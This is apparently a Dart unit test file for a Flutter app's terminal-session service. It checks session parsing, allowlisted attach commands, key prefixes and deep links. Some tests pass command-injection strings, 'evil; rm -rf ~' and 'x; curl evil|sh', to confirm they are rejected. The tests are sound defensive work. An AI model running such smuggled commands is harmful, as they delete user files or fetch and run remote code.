import 'package:flutter_test/flutter_test.dart';

import 'package:littup/herdr/herdr_service.dart';
import 'package:littup/hooks/deep_link.dart';

void main() {
  test('parseSessionsJson with default+named', () {
    const raw = '''
{"sessions":[
  {"name":"default","default":true,"running":true},
  {"name":"work","default":false,"running":true,"session_dir":"/tmp/h","socket_path":"/tmp/h/sock"}
]}''';
    final sessions = parseSessionsJson(raw);
    expect(sessions.length, 2);
    expect(sessions[0].running, isTrue);
    expect(sessions[1].sessionDir, '/tmp/h');
  });

  test('runningSessions filters stopped default', () {
    const raw = '''
{"sessions":[
  {"name":"default","default":true,"running":false},
  {"name":"work","default":false,"running":true}
]}''';
    final running = runningSessions(raw);
    expect(running.length, 1);
    expect(running.first.name, 'work');
  });

  test('buildAttachCommand allowlist', () {
    const allowed = [HerdrSessionInfo(name: 'work', isDefault: false, running: true)];
    expect(HerdrClient.buildAttachCommand('work', allowed), 'herdr session attach work');
    expect(HerdrClient.buildAttachCommand(null, allowed), 'herdr');
    expect(() => HerdrClient.buildAttachCommand('evil; rm -rf ~', allowed), throwsArgumentError);
  });

  test('prefix bytes', () {
    expect(const HerdrPrefix().firstPrefixBytes, [0x02]);
  });

  test('allowlist rejects metachars even if in list', () {
    const allowed = [
      HerdrSessionInfo(name: 'x; curl evil|sh', isDefault: false, running: true),
    ];
    expect(
      () => HerdrClient.buildAttachCommand('x; curl evil|sh', allowed),
      throwsArgumentError,
    );
  });

  test('prefix invalid code throws', () {
    expect(() => const HerdrPrefix(prefixes: ['ctrl+]']).firstPrefixBytes, throwsFormatException);
  });

  test('prefix session with space is valid', () {
    expect(const HerdrPrefix(prefixes: ['ctrl+space']).firstPrefixBytes, [0x00]);
  });

  test('parsePrefixFromConfig single and array', () {
    expect(parsePrefixFromConfig('prefix = "ctrl+b"'), ['ctrl+b']);
    expect(parsePrefixFromConfig('prefix = ["ctrl+space", "ctrl+s"]'), ['ctrl+space', 'ctrl+s']);
    expect(parsePrefixFromConfig('[keys]\n'), ['ctrl+b']);
  });

  test('deepLinkToCommand', () {
    const allowed = [
      HerdrSessionInfo(name: 'default', isDefault: true, running: true),
      HerdrSessionInfo(name: 'work', isDefault: false, running: true),
    ];
    final uri = Uri.parse('littup://herdr?workspace=ws1&session=work');
    expect(deepLinkToCommand(uri, allowed), 'herdr session attach work');
    final defUri = Uri.parse('littup://herdr?workspace=ws1');
    expect(deepLinkToCommand(defUri, allowed), 'herdr');
    expect(
      () => deepLinkToCommand(Uri.parse('littup://herdr?session=evil;rm'), allowed),
      throwsArgumentError,
    );
  });
}
